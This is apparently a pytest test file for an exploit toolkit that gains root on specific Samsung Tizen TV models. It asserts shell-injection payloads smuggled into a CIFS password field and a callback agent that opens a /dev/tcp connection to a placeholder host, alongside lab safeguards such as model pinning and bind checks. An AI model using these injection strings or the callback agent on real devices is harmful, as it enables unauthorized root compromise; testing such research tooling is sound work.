import base64
import hashlib
import io
import json
import socket
import threading
from pathlib import Path, PurePosixPath

import pytest

from tizenpwn import tu7000
from tizenpwn.sdb import SdbError
from tizenpwn.tu7000 import (
    ARTIFACT_HASHES,
    MODEL,
    PROBE_COMMAND,
    SYSTEM_HASH_COMMAND,
    AgentServer,
    CifsRouteError,
    CifsRunIdentity,
    RunnerResult,
    agent_code,
    assess_target,
    classify_uid0_once,
    fresh_agent_identity,
    fresh_identity,
    lab_context_sha256,
    uid0_predicate,
)


def probe_output(*, build: str, hashes: dict[str, str]) -> str:
    hash_lines = "".join(
        f"{value}  {path}\n" for path, value in hashes.items()
    )
    return (
        "uid=901(sdk) gid=901(sdk)\n"
        "TIZENPWN_KERNEL=4.1.10\n"
        "TIZENPWN_ARCHITECTURE=armv7l\n"
        "Tizen5/TV 5.5.0 (arm)\n"
        f"BUILD_ID={build}\n"
        "TIZENPWN_CAPABILITY_PS_AGENT=ready\n"
        "TIZENPWN_CAPABILITY_MOUNT_SMB=ready\n"
        "TIZENPWN_CAPABILITY_REMOTEPC=ready\n"
        f"{hash_lines}"
        "[exit:0]"
    )


class FakeClient:
    def __init__(
        self,
        *,
        model: str = MODEL,
        output: str | None = None,
        proof: bool = False,
    ) -> None:
        self.model = model
        self.output = output
        self.proof = proof
        self.injections: list[str] = []
        self.stage_exists = False
        self.stage_file = False

    def connect(self) -> None:
        pass

    def require_device(self) -> None:
        pass

    def reported_model(self) -> str:
        return self.model

    def require_shell_injection(self) -> None:
        pass

    def capture(self, command: str, *, timeout: float) -> object:
        if command == SYSTEM_HASH_COMMAND:
            text = "a" * 64 + "  /etc/passwd\n[exit:0]"
        elif command == PROBE_COMMAND:
            text = self.output or probe_output(
                build=tu7000.TESTED_BUILD,
                hashes=ARTIFACT_HASHES,
            )
        else:
            text = "absent\n[exit:0]"
        return type("Result", (), {"output": text, "transport_returncode": 0})()

    def inject(self, command: str, *, timeout: float) -> object:
        self.injections.append(command)
        self.stage_exists = self.proof
        return type("Result", (), {"returncode": 0})()

    def push(self, local_path: Path, remote_path: PurePosixPath) -> None:
        destination = str(remote_path)
        if destination.endswith("/attest"):
            if not self.stage_exists:
                raise SdbError(
                    "sdb push attest failed with exit 0: "
                    "error: failed to close "
                    f"'{destination}': Not a directory"
                )
            return
        if self.stage_exists:
            return
        self.stage_file = True


def test_fresh_identity_matches_lab_patterns() -> None:
    identity = fresh_identity()

    assert identity.password == (
        f"$(/usr/bin/id>{identity.marker})"
    )
    assert identity.marker.startswith("/home/owner/share/tmp/sr-")
    assert identity.share.startswith("TVROOT")
    assert identity.stage.startswith(
        "/home/owner/share/tmp/sdk_tools/r"
    )


def test_predicate_requires_regular_root_owned_marker_before_stage() -> None:
    identity = fresh_identity()
    predicate = uid0_predicate(identity)

    assert f"[ -f {identity.marker} ]" in predicate
    assert f"[ \"$(stat -c %u {identity.marker})\" = 0 ]" in predicate
    assert "grep -q '^uid=0(root) gid=0(root)'" in predicate
    assert predicate.endswith(f"mkdir {identity.stage}")


def test_exact_target_assessment_verifies_reviewed_artifacts() -> None:
    assessment = assess_target("192.0.2.10", client=FakeClient())

    assert assessment.model == MODEL
    assert (
        assessment.compatibility.fingerprint.build_id
        == tu7000.TESTED_BUILD
    )
    assert all(artifact.verified for artifact in assessment.artifacts)


def test_assessment_rejects_another_model_before_live_work() -> None:
    with pytest.raises(
        CifsRouteError,
        match=r"expected one of UN65TU7000FXZA, UN55TU700DFXZA",
    ):
        assess_target(
            "192.0.2.10",
            client=FakeClient(model="GQ55Q60TGUXZG"),
        )


def test_assessment_accepts_the_fingerprint_sibling() -> None:
    # UN55TU700DFXZA is the fingerprint-confirmed sibling recorded in
    # SUPPORTED_MODELS (build family, kernel, arch, Tizen version,
    # capabilities); the route accepts it and the assessment reports the
    # sibling model, not the pinned one.
    assessment = assess_target(
        "192.0.2.10",
        client=FakeClient(model="UN55TU700DFXZA"),
    )
    assert assessment.model == "UN55TU700DFXZA"
    assert all(artifact.verified for artifact in assessment.artifacts)


def test_assessment_rejects_artifact_hash_mismatch() -> None:
    hashes = dict(ARTIFACT_HASHES)
    first = next(iter(hashes))
    hashes[first] = "0" * 64

    with pytest.raises(CifsRouteError, match="artifact hashes did not match"):
        assess_target(
            "192.0.2.10",
            client=FakeClient(
                output=probe_output(
                    build=tu7000.TESTED_BUILD, hashes=hashes
                )
            ),
        )


def test_assessment_rejects_a_different_build() -> None:
    with pytest.raises(CifsRouteError, match="requires the tested build"):
        assess_target(
            "192.0.2.10",
            client=FakeClient(
                output=probe_output(
                    build="T-KTSU2AKUC-REL-202701010101",
                    hashes=ARTIFACT_HASHES,
                )
            ),
        )


def test_classifier_accepts_the_two_push_directory_shape() -> None:
    client = FakeClient(proof=True)
    identity = fresh_identity()

    assert classify_uid0_once(client, identity) is True
    assert client.injections == [uid0_predicate(identity)]


def test_classifier_rejects_a_created_file_without_retry() -> None:
    client = FakeClient(proof=False)
    identity = fresh_identity()

    assert classify_uid0_once(client, identity) is False
    assert len(client.injections) == 1


def test_identity_rejects_unsafe_paths() -> None:
    identity = CifsRunIdentity(
        run_id="0" * 16,
        marker="/tmp/../etc/passwd",
        share="TVROOT00000000",
        stage="/home/owner/share/tmp/sdk_tools/r" + "0" * 16,
        container="tizenpwn-cifs-" + "0" * 16,
    )

    with pytest.raises(CifsRouteError, match="marker path"):
        uid0_predicate(identity)


def test_lab_context_hash_is_stable_and_content_addressed() -> None:
    first = lab_context_sha256()
    second = lab_context_sha256()

    assert first == second
    assert len(first) == 64


def test_agent_identity_password_is_a_bounded_shell_injection() -> None:
    identity = fresh_agent_identity()

    assert identity.password.startswith(':;bash$IFS-c$IFS"$(cat$IFS')
    assert identity.path in identity.password
    assert identity.password.endswith(')"')
    assert " " not in identity.password


def test_agent_code_contains_callback_secret_and_protocol() -> None:
    identity = fresh_agent_identity()
    code = agent_code(identity, "192.0.2.10", 4567)

    assert "/dev/tcp/192.0.2.10/4567" in code
    assert identity.secret in code
    assert "sha256sum" in code
    assert "base64 -d" in code
    assert "__EXIT__" in code


def test_agent_server_accepts_a_valid_challenge() -> None:
    identity = fresh_agent_identity()
    server = AgentServer("127.0.0.1", identity.secret)
    observed: dict[str, str] = {}

    def tv_side() -> None:
        with socket.create_connection(
            ("127.0.0.1", server.port), timeout=5
        ) as connection:
            reader = connection.makefile("rb")
            writer = connection.makefile("wb")
            nonce = reader.readline().decode("ascii").strip()
            digest = hashlib.sha256(
                (nonce + identity.secret).encode("ascii")
            ).hexdigest()
            writer.write((digest + "\n").encode("ascii"))
            writer.write(b"IDENTITY uid=0(root) gid=0(root)\n")
            writer.flush()
            command = base64.b64decode(
                reader.readline().decode("ascii")
            ).decode("utf-8")
            observed["command"] = command
            writer.write(
                (
                    "RESULT 0 "
                    + base64.b64encode(b"root-output").decode("ascii")
                    + "\n"
                ).encode("ascii")
            )
            writer.flush()
            observed["exit"] = reader.readline().decode("ascii").strip()

    thread = threading.Thread(target=tv_side)
    thread.start()
    try:
        root_identity, results = server.accept_and_run(("id",), timeout=5)
    finally:
        server.close()
        thread.join(timeout=5)

    assert root_identity == "uid=0(root) gid=0(root)"
    assert results == [
        {"command": "id", "exit_code": 0, "stdout": "root-output"}
    ]
    assert observed == {"command": "id", "exit": "__EXIT__"}


def test_agent_server_rejects_a_bad_challenge() -> None:
    identity = fresh_agent_identity()
    server = AgentServer("127.0.0.1", identity.secret)

    def tv_side() -> None:
        with socket.create_connection(
            ("127.0.0.1", server.port), timeout=5
        ) as connection:
            reader = connection.makefile("rb")
            writer = connection.makefile("wb")
            reader.readline()
            writer.write(b"0" * 64 + b"\n")
            writer.flush()

    thread = threading.Thread(target=tv_side)
    thread.start()
    try:
        with pytest.raises(CifsRouteError, match="shared-secret challenge"):
            server.accept_and_run(("id",), timeout=5)
    finally:
        server.close()
        thread.join(timeout=5)


def test_cifs_lab_accepts_an_agent_identity() -> None:
    identity = fresh_agent_identity()

    lab = tu7000.CifsLab(
        identity,
        bind="192.0.2.10",
        rdp_port=3389,
        smb_port=445,
    )

    assert lab.identity.password == identity.password


class PublishInspectRunner:
    """Fake Runner whose `docker inspect` returns the given port map."""

    def __init__(self, ports: dict) -> None:
        self.ports = ports

    def run(self, arguments, *, timeout, check=True, input_text=None):
        return RunnerResult(
            returncode=0,
            stdout=json.dumps([{"NetworkSettings": {"Ports": self.ports}}]),
            stderr="",
        )


def make_lab(bind: str, ports: dict, monkeypatch, *, allow_any_bind: bool):
    if allow_any_bind:
        monkeypatch.setenv("TIZENPWN_ALLOW_ANY_BIND", "1")
    else:
        monkeypatch.delenv("TIZENPWN_ALLOW_ANY_BIND", raising=False)
    return tu7000.CifsLab(
        fresh_identity(),
        bind=bind,
        rdp_port=3389,
        smb_port=445,
        runner=PublishInspectRunner(ports),
    )


def test_publish_accepts_a_dual_stack_wildcard(monkeypatch) -> None:
    # The documented dual-stack shape — one 0.0.0.0 and one :: entry per
    # port describe the same single binding and must normalise to one.
    ports = {
        "3389/tcp": [
            {"HostIp": "0.0.0.0", "HostPort": "3389"},
            {"HostIp": "::", "HostPort": "3389"},
        ],
        "445/tcp": [
            {"HostIp": "0.0.0.0", "HostPort": "445"},
            {"HostIp": "::", "HostPort": "445"},
        ],
    }
    lab = make_lab("0.0.0.0", ports, monkeypatch, allow_any_bind=True)
    lab._require_exact_publish()


def test_publish_dedupes_duplicate_wildcard_entries(monkeypatch) -> None:
    ports = {
        "3389/tcp": [
            {"HostIp": "0.0.0.0", "HostPort": "3389"},
            {"HostIp": "0.0.0.0", "HostPort": "3389"},
        ],
        "445/tcp": [{"HostIp": "0.0.0.0", "HostPort": "445"}],
    }
    lab = make_lab("0.0.0.0", ports, monkeypatch, allow_any_bind=True)
    lab._require_exact_publish()


def test_publish_rejects_a_foreign_address(monkeypatch) -> None:
    ports = {
        "3389/tcp": [{"HostIp": "192.0.2.9", "HostPort": "3389"}],
        "445/tcp": [{"HostIp": "192.0.2.9", "HostPort": "445"}],
    }
    lab = make_lab("0.0.0.0", ports, monkeypatch, allow_any_bind=True)
    with pytest.raises(CifsRouteError, match="configured host address"):
        lab._require_exact_publish()


def test_publish_accepts_a_concrete_bind() -> None:
    ports = {
        "3389/tcp": [{"HostIp": "192.0.2.10", "HostPort": "3389"}],
        "445/tcp": [{"HostIp": "192.0.2.10", "HostPort": "445"}],
    }
    lab = tu7000.CifsLab(
        fresh_identity(),
        bind="192.0.2.10",
        rdp_port=3389,
        smb_port=445,
        runner=PublishInspectRunner(ports),
    )
    lab._require_exact_publish()


def test_publish_rejects_a_wrong_port() -> None:
    ports = {
        "3389/tcp": [{"HostIp": "192.0.2.10", "HostPort": "3390"}],
        "445/tcp": [{"HostIp": "192.0.2.10", "HostPort": "445"}],
    }
    lab = tu7000.CifsLab(
        fresh_identity(),
        bind="192.0.2.10",
        rdp_port=3389,
        smb_port=445,
        runner=PublishInspectRunner(ports),
    )
    with pytest.raises(CifsRouteError, match="configured host address"):
        lab._require_exact_publish()


def test_cifs_lab_rejects_wildcard_bind_without_the_escape(monkeypatch) -> None:
    monkeypatch.delenv("TIZENPWN_ALLOW_ANY_BIND", raising=False)
    with pytest.raises(CifsRouteError, match="concrete host address"):
        tu7000.CifsLab(
            fresh_identity(), bind="0.0.0.0", rdp_port=3389, smb_port=445
        )


def test_cifs_lab_accepts_wildcard_bind_with_the_escape(monkeypatch, capsys) -> None:
    # The escape hatch is allowed but never silent.
    monkeypatch.setenv("TIZENPWN_ALLOW_ANY_BIND", "1")
    lab = tu7000.CifsLab(
        fresh_identity(), bind="0.0.0.0", rdp_port=3389, smb_port=445
    )
    assert lab.bind == "0.0.0.0"
    assert "TIZENPWN_ALLOW_ANY_BIND=1" in capsys.readouterr().out


def test_console_prompter_requires_a_tty_without_the_escape(monkeypatch) -> None:
    monkeypatch.delenv("TIZENPWN_PIPE_GATES", raising=False)
    monkeypatch.setattr(tu7000.sys, "stdin", io.StringIO(""))
    with pytest.raises(CifsRouteError, match="interactive terminal"):
        tu7000.ConsolePrompter(timeout=1.0)("Gate one", "READY")


def test_console_prompter_pipe_gates_warn_once(monkeypatch, capsys) -> None:
    # TIZENPWN_PIPE_GATES downgrades the interactive guarantee; the warning
    # is printed once per prompter, not per gate.
    monkeypatch.setenv("TIZENPWN_PIPE_GATES", "1")
    monkeypatch.setattr(tu7000.sys, "stdin", io.StringIO("READY\nREADY\n"))
    monkeypatch.setattr(
        tu7000.select,
        "select",
        lambda fds, w, x, t: (list(fds), [], []),
    )
    prompter = tu7000.ConsolePrompter(timeout=1.0)
    prompter("Gate one", "READY")
    prompter("Gate two", "READY")
    output = capsys.readouterr().out
    assert output.count("WARNING: TIZENPWN_PIPE_GATES=1") == 1
